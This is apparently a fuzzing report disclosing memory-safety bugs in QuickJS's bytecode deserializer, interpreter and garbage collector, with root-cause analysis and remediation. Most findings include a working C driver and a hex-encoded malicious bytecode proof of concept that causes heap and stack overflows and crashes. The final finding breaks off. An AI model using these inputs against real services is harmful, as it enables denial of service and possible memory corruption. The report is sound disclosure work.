# quickjs

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-125, CWE-787
**Upstream report**: [#547](https://github.com/bellard/quickjs/issues/547), [#548](https://github.com/bellard/quickjs/issues/548), [#549](https://github.com/bellard/quickjs/issues/549), [#550](https://github.com/bellard/quickjs/issues/550), [#551](https://github.com/bellard/quickjs/issues/551)
**Evidence type**: ASAN

---


## Finding 1: OOB read / invalid free in free_function_bytecode on the JS_ReadObject deserialization-failure free path

- **Severity**: high
- **CWE**: CWE-125 / CWE-787
- **Sanitizer**: AddressSanitizer + UndefinedBehaviorSanitizer
- **Location**: `src/quickjs.c:36299-36316 free_function_bytecode() / quickjs.c:1602 __js_free(); triggered from the JS_ReadFunctionTag deserialization-failure release path quickjs.c:38942`

**Root cause.** JS_ReadFunctionTag (quickjs.c:38744) deserializes a function bytecode by reading the count/length fields cpool_count / closure_var_count / local_count / byte_code_len from the input via bc_get_leb128_int, accumulating them as uint64 to compute function_size, and allocating with js_mallocz (quickjs.c:38803-38816). These fields can be negative or huge: a negative int promoted to uint64 underflows the sum and can bypass the INT32_MAX guard, so the allocation is too small and the subsequent field writes (cpool/vardefs/closure_var/byte_code) go out of bounds; when JS_ReadObjectRec fails to read a cpool value and jumps to the fail path (quickjs.c:38941-38943), JS_FreeValue -> free_gc_object -> free_function_bytecode walks b->vardefs[0..arg_count+var_count), b->cpool[0..cpool_count) and b->closure_var[0..closure_var_count) using the same attacker-controlled counts, while the real allocation does not match, producing an OOB read (ASAN heap-buffer-overflow READ size 4/8) and an invalid free (__js_free dereferences a corrupted JSMallocBlockHeader, UBSAN misaligned 0xbebebebe..., or a SEGV).

**Impact.** An attacker fully controls the count/length fields in the deserialized input, deterministically triggering: (1) heap OOB reads (READ size 4/8 past the allocated block, an information-disclosure surface); (2) invalid frees that corrupt heap block headers (UBSAN misaligned free); (3) direct SEGV crashes. In any application that loads untrusted QuickJS bytecode (qjs interpreter loading .qjsc artifacts, embedded/server endpoints receiving precompiled scripts), this is remote denial of service; the OOB-read plus heap-corruption combination has a theoretical upgrade path toward arbitrary write / code execution (requires heap grooming).

**Remediation.** (1) Validate each count read by JS_ReadFunctionTag immediately: non-negative, element-size multiplication must not overflow the uint64 sum, and consistent with remaining input length; (2) the fail free path must use the actually-allocated field counts, not attacker-controlled input counts; (3) free_function_bytecode loop bounds should use the real allocated counts; (4) centralize whitelist validation of deserialized metadata (mirroring the upstream JS_ReadFunctionBytecode bounds fixes for the corresponding CVEs).

**Reproduction.**

- PoC file: `afl_crashes/id:000000,sig:06,src:000026,time:68369,execs:2119,op:quick,pos:24`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==2076175==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7ca900fe08e4 at pc 0x55bac4e98f6b bp 0x7ffe8a781a40 sp 0x7ffe8a781a38
READ of size 4 at 0x7ca900fe08e4 thread T0
    #0 0x55bac4e98f6a  (quickjs_readobject_fuzzer+0x28bf6a)  [free_function_bytecode: quickjs.c:36299]
    #1 0x55bac4d7bf9f  (quickjs_readobject_fuzzer+0x16ef9f)  [JS_FreeValueRT / free_gc_object]
    #2 0x55bac4f3e230  (quickjs_readobject_fuzzer+0x331230)  [JS_ReadFunctionTag fail path: quickjs.c:38942]
    #3 0x55bac4e3f162  (quickjs_readobject_fuzzer+0x232162)  [JS_ReadObjectRec]
    #4 0x55bac4f40397  (quickjs_readobject_fuzzer+0x333397)  [JS_ReadObject]
0x7ca900fe08e4 is located 0 bytes after 612-byte region [0x7ca900fe0680,0x7ca900fe08e4)
SUMMARY: AddressSanitizer: heap-buffer-overflow (quickjs_readobject_fuzzer+0x28bf6a)
==2076175==ABORTING
(note: under the AFL/libAFLDriver driver environment the shell observes exit=1; a bare process observes SIGABRT exit=134)
```

**Reproducer command.**

```bash
cat > driver.c <<'EOF'
#include "quickjs.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
static int n; static int ih(JSRuntime*r,void*o){return ++n>100;}
int main(int c,char**v){FILE*f=fopen(v[1],"rb");if(!f)return 0;fseek(f,0,SEEK_END);long z=ftell(f);fseek(f,0,SEEK_SET);uint8_t*b=malloc(z?z:1);fread(b,1,z,f);fclose(f);
JSRuntime*r=JS_NewRuntime();JSContext*x=JS_NewContext(r);JS_SetMemoryLimit(r,0x4000000);JS_SetMaxStackSize(r,0x10000);JS_SetInterruptHandler(r,ih,0);
const int F[4]={JS_READ_OBJ_BYTECODE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE,JS_READ_OBJ_REFERENCE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE|JS_READ_OBJ_SAB};
for(int i=0;i<4;i++){JSValue o=JS_ReadObject(x,b,z,F[i]);if(JS_IsException(o)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);continue;}if(JS_VALUE_GET_TAG(o)==JS_TAG_MODULE)if(JS_ResolveModule(x,o)<0){JS_FreeValue(x,o);continue;}n=0;JSValue q=JS_EvalFunction(x,o);if(JS_IsException(q)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);}else JS_FreeValue(x,q);}
JS_FreeContext(x);JS_FreeRuntime(r);return 0;}
EOF
echo '05000d0103000800020800040800000000000c0000000100c70001000000010029' | xxd -r -p > poc.bin
# run from the QuickJS 2026-06-04 source directory; compiled with ASAN+UBSAN (-fno-sanitize=function is a workaround for the upstream UBSAN function false positive)
clang -fsanitize=address,undefined -fno-sanitize-recover=all -fno-sanitize=function -fwrapv -D_GNU_SOURCE -DCONFIG_VERSION=\"2026-06-04\" -I. -w driver.c quickjs.c dtoa.c libregexp.c libunicode.c cutils.c quickjs-libc.c -lm -ldl -lpthread -o fuzzer
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./fuzzer poc.bin
# expected: AddressSanitizer: heap-buffer-overflow READ of size 4 (0 bytes past a 612-byte heap block), ABORTING
```

---

## Finding 2: Null-pointer dereference executing a deserialized function object (js_closure2/get_var_ref/js_closure)

- **Severity**: high
- **CWE**: CWE-476
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/quickjs.c:17007 get_var_ref()(sf==NULL) / 17276,17285 js_closure2()(b==NULL) / 17323 js_closure()(cur_var_refs[cv->var_idx]==NULL)`

**Root cause.** A function object deserialized by JS_ReadObject can have a NULL JSFunctionBytecode (e.g. a closure reference pointing at an empty function-bytecode slot), or closure-variable metadata (closure_var / var_refs) inconsistent with the input. During JS_EvalFunction execution, JS_CallInternal calls js_closure2/js_closure/get_var_ref, which dereference these uninitialized/NULL fields: js_closure2:17276 reads b->closure_var_count, 17285 reads b->closure_var[i].closure_type, get_var_ref:17007 reads sf->cur_func, js_closure:17323 reads cur_var_refs[cv->var_idx] — all null/dangling-pointer accesses.

**Impact.** Deterministic null-pointer crash at the execution stage (UBSAN null-pointer-deref / SIGILL trap; SEGV on non-sanitized builds), a denial-of-service for hosts that load malicious bytecode. No disclosure or write primitive — a pure crash-class defect, same family as the known zero-bytecode (issue4) null-pointer bug in the repro environment.

**Remediation.** (1) Validate b (function_bytecode) is non-NULL before js_closure/js_closure2 dereference it — deserialization should raise an exception for an empty closure body rather than emit a NULL reference; (2) check sf is non-NULL in get_var_ref; (3) bounds-check cur_var_refs[cv->var_idx] against the allocated var_refs array in js_closure.

**Reproduction.**

- PoC file: `afl_crashes/id:000001,sig:04,src:000026,time:73045,execs:2351,op:havoc,rep:1`
- Exit code: `132`

```
/work:17276:12: runtime error: member access within null pointer of type 'JSFunctionBytecode' (aka 'struct JSFunctionBytecode')
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:17276:12
(equivalent build measured: UBSAN reporting build exit=1; fuzz binary is -fsanitize-trap silent mode exit=132/SIGILL)
```

**Reproducer command.**

```bash
cat > driver.c <<'EOF'
#include "quickjs.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
static int n; static int ih(JSRuntime*r,void*o){return ++n>100;}
int main(int c,char**v){FILE*f=fopen(v[1],"rb");if(!f)return 0;fseek(f,0,SEEK_END);long z=ftell(f);fseek(f,0,SEEK_SET);uint8_t*b=malloc(z?z:1);fread(b,1,z,f);fclose(f);
JSRuntime*r=JS_NewRuntime();JSContext*x=JS_NewContext(r);JS_SetMemoryLimit(r,0x4000000);JS_SetMaxStackSize(r,0x10000);JS_SetInterruptHandler(r,ih,0);
const int F[4]={JS_READ_OBJ_BYTECODE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE,JS_READ_OBJ_REFERENCE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE|JS_READ_OBJ_SAB};
for(int i=0;i<4;i++){JSValue o=JS_ReadObject(x,b,z,F[i]);if(JS_IsException(o)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);continue;}if(JS_VALUE_GET_TAG(o)==JS_TAG_MODULE)if(JS_ResolveModule(x,o)<0){JS_FreeValue(x,o);continue;}n=0;JSValue q=JS_EvalFunction(x,o);if(JS_IsException(q)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);}else JS_FreeValue(x,q);}
JS_FreeContext(x);JS_FreeRuntime(r);return 0;}
EOF
echo '05000d0100000100000001000000010029000c0000000100000001000000010029' | xxd -r -p > poc.bin
clang -fsanitize=address,undefined -fno-sanitize-recover=all -fno-sanitize=function -fwrapv -D_GNU_SOURCE -DCONFIG_VERSION=\"2026-06-04\" -I. -w driver.c quickjs.c dtoa.c libregexp.c libunicode.c cutils.c quickjs-libc.c -lm -ldl -lpthread -o fuzzer
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./fuzzer poc.bin
# expected: UBSAN runtime error: member access within null pointer of type 'JSFunctionBytecode' (quickjs.c:17276:12); the fuzz binary is SIGILL/exit 132, a UBSAN reporting build exit 1
```

---

## Finding 3: Null-pointer arithmetic on a NULL cpool in JS_CallInternal OP_fclosure8

- **Severity**: high
- **CWE**: CWE-476
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/quickjs.c:17915 JS_CallInternal() CASE(OP_fclosure8): js_closure(ctx, JS_DupValue(ctx, b->cpool[*pc++]), ...) (b->cpool is NULL)`

**Root cause.** The deserialized function-bytecode object has a NULL constant-pool pointer (cpool), yet the bytecode stream still contains an OP_fclosure8 instruction that indexes cpool to obtain a function object. When JS_CallInternal reaches quickjs.c:17915 it performs `*pc++` subscript arithmetic on the NULL cpool (offset 3040 = 380 cpool slots), and UBSAN reports 'applying non-zero offset 3040 to null pointer'. Root cause: cpool_count is inconsistent with the bytecode content after deserialization — the bytecode references cpool but the array was not allocated or was allocated too small.

**Impact.** Crash at the execution stage (UBSAN null-pointer arithmetic; SEGV on non-sanitized builds). Denial of service for hosts loading malicious bytecode. No disclosure or write primitive.

**Remediation.** Enforce cpool consistency at deserialization: when parsing an instruction that references a cpool index, guarantee cpool was allocated with cpool_count and the index is < cpool_count; in JS_CallInternal, before OP_fclosure8 / OP_push_const8, verify b->cpool is non-NULL and the index is in bounds.

**Reproduction.**

- PoC file: `afl_crashes/id:000004,sig:04,src:000026,time:83752,execs:2678,op:havoc,rep:6`
- Exit code: `132`

```
/work:17915:54: runtime error: applying non-zero offset 3040 to null pointer
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:17915:54
(equivalent build measured: UBSAN reporting build exit=1; fuzz binary SIGILL/exit 132)
```

**Reproducer command.**

```bash
cat > driver.c <<'EOF'
#include "quickjs.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
static int n; static int ih(JSRuntime*r,void*o){return ++n>100;}
int main(int c,char**v){FILE*f=fopen(v[1],"rb");if(!f)return 0;fseek(f,0,SEEK_END);long z=ftell(f);fseek(f,0,SEEK_SET);uint8_t*b=malloc(z?z:1);fread(b,1,z,f);fclose(f);
JSRuntime*r=JS_NewRuntime();JSContext*x=JS_NewContext(r);JS_SetMemoryLimit(r,0x4000000);JS_SetMaxStackSize(r,0x10000);JS_SetInterruptHandler(r,ih,0);
const int F[4]={JS_READ_OBJ_BYTECODE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE,JS_READ_OBJ_REFERENCE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE|JS_READ_OBJ_SAB};
for(int i=0;i<4;i++){JSValue o=JS_ReadObject(x,b,z,F[i]);if(JS_IsException(o)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);continue;}if(JS_VALUE_GET_TAG(o)==JS_TAG_MODULE)if(JS_ResolveModule(x,o)<0){JS_FreeValue(x,o);continue;}n=0;JSValue q=JS_EvalFunction(x,o);if(JS_IsException(q)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);}else JS_FreeValue(x,q);}
JS_FreeContext(x);JS_FreeRuntime(r);return 0;}
EOF
echo '05000cf4030008001001000c00000001ffffffe5000000010000000408000000000c00000001ffffffe50000000100000d0103000800fb0800040800000000000c0000000100000001000000010029010029' | xxd -r -p > poc.bin
clang -fsanitize=address,undefined -fno-sanitize-recover=all -fno-sanitize=function -fwrapv -D_GNU_SOURCE -DCONFIG_VERSION=\"2026-06-04\" -I. -w driver.c quickjs.c dtoa.c libregexp.c libunicode.c cutils.c quickjs-libc.c -lm -ldl -lpthread -o fuzzer
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./fuzzer poc.bin
# expected: UBSAN runtime error: applying non-zero offset 3040 to null pointer (quickjs.c:17915:54)
```

---

## Finding 4: JS_CallInternal stack-frame OOB write/read (undersized frame stack, dynamic-stack-buffer-overflow)

- **Severity**: high
- **CWE**: CWE-787 / CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `src/quickjs.c:17931 (WRITE, OP_null *sp++=JS_NULL) / 18048 (READ, OP_dup3 sp[0]=sp[-3]) JS_CallInternal() frame stack out of bounds`

**Root cause.** JS_CallInternal allocates the stack frame local_buf with alloca at entry based on deserialized function-bytecode metadata (arg_count/var_count/stack_size). Malformed input makes these values too small (undersized frame stack), while the bytecode interpreter keeps pushing/popping stack values (moving sp); sp crosses the frame boundary: the OOB WRITE happens at quickjs.c:17931 OP_null `*sp++ = JS_NULL` (an 8-byte JSValue), the OOB READ at 18048 OP_dup3 `sp[0] = JS_DupValue(ctx, sp[-3])`. The mismatch between frame size and actual bytecode stack depth is the root cause.

**Impact.** Stack OOB write (WRITE size 8) and read (READ size 8), ASAN dynamic-stack-buffer-overflow. It can corrupt adjacent stack-frame data but in practice crashes the process (DoS); the written values are engine-generated JSValues (partly influenced by attacker input). In combination with other primitives there is a theoretical stack-corruption escalation, but the current evidence is crash/DoS. Same path as the known issue5 (undersized frame stack OOB read) in the repro environment.

**Remediation.** (1) Validate stack depth at deserialization: statically sum each instruction's net stack effect and require max stack depth <= stack_size, else raise an exception; (2) add a runtime check of sp against the frame bounds in JS_CallInternal; (3) framework fix: a static stack-depth verification pass over deserialized bytecode before execution.

**Reproduction.**

- PoC file: `afl_crashes/id:000012,sig:06,src:000009,time:129312,execs:3516,op:havoc,rep:4`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==2076632==ERROR: AddressSanitizer: dynamic-stack-buffer-overflow on address 0x7ffc4a8fa2e0 at pc 0x55b1d69e24a1 bp 0x7ffc4a8fa2b0 sp 0x7ffc4a8fa2a8
WRITE of size 8 at 0x7ffc4a8fa2e0 thread T0
    #0 0x55b1d69e24a0  (quickjs_readobject_fuzzer+0x21a4a0)  [JS_CallInternal: quickjs.c:17931]
    #1 0x55b1d69f1270  (quickjs_readobject_fuzzer+0x229270)  [JS_EvalFunctionInternal]
    #2 0x55b1d69f0ef3  (quickjs_readobject_fuzzer+0x228ef3)  [JS_EvalFunction]
    #3 0x55b1d6904a7c  (quickjs_readobject_fuzzer+0x13ca7c)  [try_read_object: harness.c]
Address 0x7ffc4a8fa2e0 is located in stack of thread T0
SUMMARY: AddressSanitizer: dynamic-stack-buffer-overflow (quickjs_readobject_fuzzer+0x21a4a0)
==2076632==ABORTING
(note: under the AFL/libAFLDriver driver environment the shell observes exit=1; a bare process observes SIGABRT exit=134)
```

**Reproducer command.**

```bash
cat > driver.c <<'EOF'
#include "quickjs.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
static int n; static int ih(JSRuntime*r,void*o){return ++n>100;}
int main(int c,char**v){FILE*f=fopen(v[1],"rb");if(!f)return 0;fseek(f,0,SEEK_END);long z=ftell(f);fseek(f,0,SEEK_SET);uint8_t*b=malloc(z?z:1);fread(b,1,z,f);fclose(f);
JSRuntime*r=JS_NewRuntime();JSContext*x=JS_NewContext(r);JS_SetMemoryLimit(r,0x4000000);JS_SetMaxStackSize(r,0x10000);JS_SetInterruptHandler(r,ih,0);
const int F[4]={JS_READ_OBJ_BYTECODE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE,JS_READ_OBJ_REFERENCE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE|JS_READ_OBJ_SAB};
for(int i=0;i<4;i++){JSValue o=JS_ReadObject(x,b,z,F[i]);if(JS_IsException(o)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);continue;}if(JS_VALUE_GET_TAG(o)==JS_TAG_MODULE)if(JS_ResolveModule(x,o)<0){JS_FreeValue(x,o);continue;}n=0;JSValue q=JS_EvalFunction(x,o);if(JS_IsException(q)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);}else JS_FreeValue(x,q);}
JS_FreeContext(x);JS_FreeRuntime(r);return 0;}
EOF
echo '05000c000000000000000000000000000000000000000600000003000000fffdffff0f00' | xxd -r -p > poc.bin
clang -fsanitize=address,undefined -fno-sanitize-recover=all -fno-sanitize=function -fwrapv -D_GNU_SOURCE -DCONFIG_VERSION=\"2026-06-04\" -I. -w driver.c quickjs.c dtoa.c libregexp.c libunicode.c cutils.c quickjs-libc.c -lm -ldl -lpthread -o fuzzer
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./fuzzer poc.bin
# expected: AddressSanitizer: dynamic-stack-buffer-overflow WRITE of size 8 (JS_CallInternal quickjs.c:17931), ABORTING
```

---

## Finding 5: OOB req_module_entries read in module linking (js_inner_module_linking)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/quickjs.c:30724 js_inner_module_linking(): m->req_module_entries[mi->req_module_idx].module`

**Root cause.** When JS_ReadModule deserializes a module definition, import_entries[i].req_module_idx is taken directly from the input (leb128-decoded). js_inner_module_linking does not compare it against m->req_module_entries_size before indexing m->req_module_entries[mi->req_module_idx] (quickjs.c:30724), producing an OOB read (UBSAN 'applying non-zero offset 256 to null pointer', i.e. req_module_entries is empty while the index is 256).

**Impact.** OOB read during module linking, crashing the process (DoS). If req_module_entries is non-empty but the index is OOB, adjacent heap data can be read (potential info disclosure). Triggered by deserializing a malicious module object and calling JS_ResolveModule.

**Remediation.** Validate mi->req_module_idx < m->req_module_entries_size before the access in js_inner_module_linking; also validate req_module_idx against req_module_entries_size when JS_ReadModule deserializes import_entries, raising an exception otherwise.

**Reproduction.**

- PoC file: `afl_crashes/id:000003,sig:04,src:000026,time:79447,execs:2591,op:havoc,rep:16`
- Exit code: `132`

```
/work:30724:18: runtime error: applying non-zero offset 256 to null pointer
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:30724:18
(equivalent build measured: UBSAN reporting build exit=1; fuzz binary SIGILL/exit 132)
```

**Reproducer command.**

```bash
cat > driver.c <<'EOF'
#include "quickjs.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
static int n; static int ih(JSRuntime*r,void*o){return ++n>100;}
int main(int c,char**v){FILE*f=fopen(v[1],"rb");if(!f)return 0;fseek(f,0,SEEK_END);long z=ftell(f);fseek(f,0,SEEK_SET);uint8_t*b=malloc(z?z:1);fread(b,1,z,f);fclose(f);
JSRuntime*r=JS_NewRuntime();JSContext*x=JS_NewContext(r);JS_SetMemoryLimit(r,0x4000000);JS_SetMaxStackSize(r,0x10000);JS_SetInterruptHandler(r,ih,0);
const int F[4]={JS_READ_OBJ_BYTECODE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE,JS_READ_OBJ_REFERENCE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE|JS_READ_OBJ_SAB};
for(int i=0;i<4;i++){JSValue o=JS_ReadObject(x,b,z,F[i]);if(JS_IsException(o)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);continue;}if(JS_VALUE_GET_TAG(o)==JS_TAG_MODULE)if(JS_ResolveModule(x,o)<0){JS_FreeValue(x,o);continue;}n=0;JSValue q=JS_EvalFunction(x,o);if(JS_IsException(q)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);}else JS_FreeValue(x,q);}
JS_FreeContext(x);JS_FreeRuntime(r);return 0;}
EOF
echo '05000d010000087f020800010000000408080808f3070808080808eb0808080808080208000408000000000088ebff0801f2ff0001ff07080b08080808020800040800000000008800000801f2ff000100000001000100d6' | xxd -r -p > poc.bin
clang -fsanitize=address,undefined -fno-sanitize-recover=all -fno-sanitize=function -fwrapv -D_GNU_SOURCE -DCONFIG_VERSION=\"2026-06-04\" -I. -w driver.c quickjs.c dtoa.c libregexp.c libunicode.c cutils.c quickjs-libc.c -lm -ldl -lpthread -o fuzzer
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./fuzzer poc.bin
# expected: UBSAN runtime error: applying non-zero offset 256 to null pointer (quickjs.c:30724:18)
```

---

## Finding 6: Bytecode deserializer indexes the opcode table out of bounds (JS_ReadFunctionBytecode)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/quickjs.c:38642 JS_ReadFunctionBytecode(): len = short_opcode_info(op).size(op=274 > const JSOpCode[263])`

**Root cause.** While scanning the bytecode stream (while(pos < bc_len)) to validate instruction sizes/formats, JS_ReadFunctionBytecode indexes the global opcode table with short_opcode_info(op) using `op = bc_buf[pos]` (quickjs.c:38642) without first checking op is a legal opcode. The input can encode op=274 (0x112), larger than the table size 263, and UBSAN reports 'index 274 out of bounds for type const JSOpCode[263]' — an OOB read of a read-only table.

**Impact.** OOB read of a read-only opcode table at the deserialization stage (UBSAN OOB array index / SIGILL trap), crashing the process (DoS). The data read is adjacent read-only table content (low disclosure value), but it proves the deserializer performs no opcode validation; the fake instruction metadata read OOB is then used for subsequent parsing, which can amplify into other memory errors.

**Remediation.** In the JS_ReadFunctionBytecode loop, first check op < the number of legal opcodes (OP_COUNT / table size) and raise an exception for invalid op (bc_read_error_end); also add static bounds protection to short_opcode_info.

**Reproduction.**

- PoC file: `afl_crashes/id:000014,sig:04,src:000009,time:130742,execs:3554,op:havoc,rep:2`
- Exit code: `132`

```
/work:38642:15: runtime error: index 274 out of bounds for type 'const JSOpCode[263]' (aka 'const struct JSOpCode[263]')
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:38642:15
(equivalent build measured: UBSAN reporting build exit=1; fuzz binary SIGILL/exit 132)
```

**Reproducer command.**

```bash
cat > driver.c <<'EOF'
#include "quickjs.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
static int n; static int ih(JSRuntime*r,void*o){return ++n>100;}
int main(int c,char**v){FILE*f=fopen(v[1],"rb");if(!f)return 0;fseek(f,0,SEEK_END);long z=ftell(f);fseek(f,0,SEEK_SET);uint8_t*b=malloc(z?z:1);fread(b,1,z,f);fclose(f);
JSRuntime*r=JS_NewRuntime();JSContext*x=JS_NewContext(r);JS_SetMemoryLimit(r,0x4000000);JS_SetMaxStackSize(r,0x10000);JS_SetInterruptHandler(r,ih,0);
const int F[4]={JS_READ_OBJ_BYTECODE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE,JS_READ_OBJ_REFERENCE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE|JS_READ_OBJ_SAB};
for(int i=0;i<4;i++){JSValue o=JS_ReadObject(x,b,z,F[i]);if(JS_IsException(o)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);continue;}if(JS_VALUE_GET_TAG(o)==JS_TAG_MODULE)if(JS_ResolveModule(x,o)<0){JS_FreeValue(x,o);continue;}n=0;JSValue q=JS_EvalFunction(x,o);if(JS_IsException(q)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);}else JS_FreeValue(x,q);}
JS_FreeContext(x);JS_FreeRuntime(r);return 0;}
EOF
echo '05000cfffffff100000001000000000100ffffff0f00' | xxd -r -p > poc.bin
clang -fsanitize=address,undefined -fno-sanitize-recover=all -fno-sanitize=function -fwrapv -D_GNU_SOURCE -DCONFIG_VERSION=\"2026-06-04\" -I. -w driver.c quickjs.c dtoa.c libregexp.c libunicode.c cutils.c quickjs-libc.c -lm -ldl -lpthread -o fuzzer
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./fuzzer poc.bin
# expected: UBSAN runtime error: index 274 out of bounds for type 'const JSOpCode[263]' (quickjs.c:38642:15)
```

---

## Finding 7: GC mark_children OOB read walking the constant pool (cpool_count inconsistent with the actual allocation)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `src/quickjs.c:6619 mark_children()(JS_GC_OBJ_TYPE_FUNCTION_BYTECODE: JS_MarkValue(rt, b->cpool[i]))`

**Root cause.** A deserialized JSFunctionBytecode has a cpool_count that does not match the actually-allocated cpool array size (the allocation size is decided by a different set of input fields, or the cpool array is tiny). When GC runs mark_children it iterates b->cpool[0..cpool_count) (quickjs.c:6618-6620) using b->cpool_count, reading OOB (ASAN heap-buffer-overflow READ size 8, 0 bytes past a 262231-byte region). cpool_count is an attacker-controlled large value with no bounds check at GC time.

**Impact.** Heap OOB read at GC time (READ size 8), crashing the process (DoS). The read-out pointers are treated as JSValues and passed to JS_MarkValue; if a value is a fake object pointer it may be dereferenced further (SEGV) or mis-marked; the OOB read itself is a heap-disclosure surface.

**Remediation.** Record the actual allocated cpool size at deserialization and use it (not cpool_count) as the mark_children loop bound; enforce cpool_count == allocated cpool array size during deserialization; apply the same whitelist validation to count fields consumed by GC traversal.

**Reproduction.**

- PoC file: `afl_crashes/id:000011,sig:06,src:000009,time:128912,execs:3510,op:havoc,rep:2`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==2076590==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7fb00f846850 at pc 0x55fb95c759d8 bp 0x7ffee48f3e00 sp 0x7ffee48f3df8
READ of size 8 at 0x7fb00f846850 thread T0
    #0 0x55fb95c759d7  (quickjs_readobject_fuzzer+0x2999d7)  [mark_children: quickjs.c:6619]
    #1 0x55fb95c6ae51  (quickjs_readobject_fuzzer+0x28ee51)  [gc_decref / JS_MarkValue]
    #2 0x55fb95c79250  (quickjs_readobject_fuzzer+0x29d250)  [js_trigger_gc / JS_RunGC]
0x7fb00f846857 is located 0 bytes after 262231-byte region [0x7fb00f806800,0x7fb00f846857)
SUMMARY: AddressSanitizer: heap-buffer-overflow (quickjs_readobject_fuzzer+0x2999d7)
==2076590==ABORTING
(note: under the AFL/libAFLDriver driver environment the shell observes exit=1; a bare process observes SIGABRT exit=134)
```

**Reproducer command.**

```bash
cat > driver.c <<'EOF'
#include "quickjs.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
static int n; static int ih(JSRuntime*r,void*o){return ++n>100;}
int main(int c,char**v){FILE*f=fopen(v[1],"rb");if(!f)return 0;fseek(f,0,SEEK_END);long z=ftell(f);fseek(f,0,SEEK_SET);uint8_t*b=malloc(z?z:1);fread(b,1,z,f);fclose(f);
JSRuntime*r=JS_NewRuntime();JSContext*x=JS_NewContext(r);JS_SetMemoryLimit(r,0x4000000);JS_SetMaxStackSize(r,0x10000);JS_SetInterruptHandler(r,ih,0);
const int F[4]={JS_READ_OBJ_BYTECODE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE,JS_READ_OBJ_REFERENCE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE|JS_READ_OBJ_SAB};
for(int i=0;i<4;i++){JSValue o=JS_ReadObject(x,b,z,F[i]);if(JS_IsException(o)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);continue;}if(JS_VALUE_GET_TAG(o)==JS_TAG_MODULE)if(JS_ResolveModule(x,o)<0){JS_FreeValue(x,o);continue;}n=0;JSValue q=JS_EvalFunction(x,o);if(JS_IsException(q)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);}else JS_FreeValue(x,q);}
JS_FreeContext(x);JS_FreeRuntime(r);return 0;}
EOF
echo '05000c000b0000010000000100ff7ffffffff0f00' | xxd -r -p > poc.bin
clang -fsanitize=address,undefined -fno-sanitize-recover=all -fno-sanitize=function -fwrapv -D_GNU_SOURCE -DCONFIG_VERSION=\"2026-06-04\" -I. -w driver.c quickjs.c dtoa.c libregexp.c libunicode.c cutils.c quickjs-libc.c -lm -ldl -lpthread -o fuzzer
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./fuzzer poc.bin
# expected: AddressSanitizer: heap-buffer-overflow READ of size 8 (mark_children quickjs.c:6619), ABORTING
```

---

## Finding 8: JS_FreeRuntime GC-object-list assertion failure (deserialization-driven state corruption)

- **Severity**: medium
- **CWE**: CWE-125 (presumed indirect consequence of an out-of-bounds read/write corrupting a reference count)
- **Sanitizer**: None (in-library assert, SIGABRT)
- **Location**: `src/quickjs.c:2464 JS_FreeRuntime(): Assertion `list_empty(&rt->gc_obj_list)' failed`

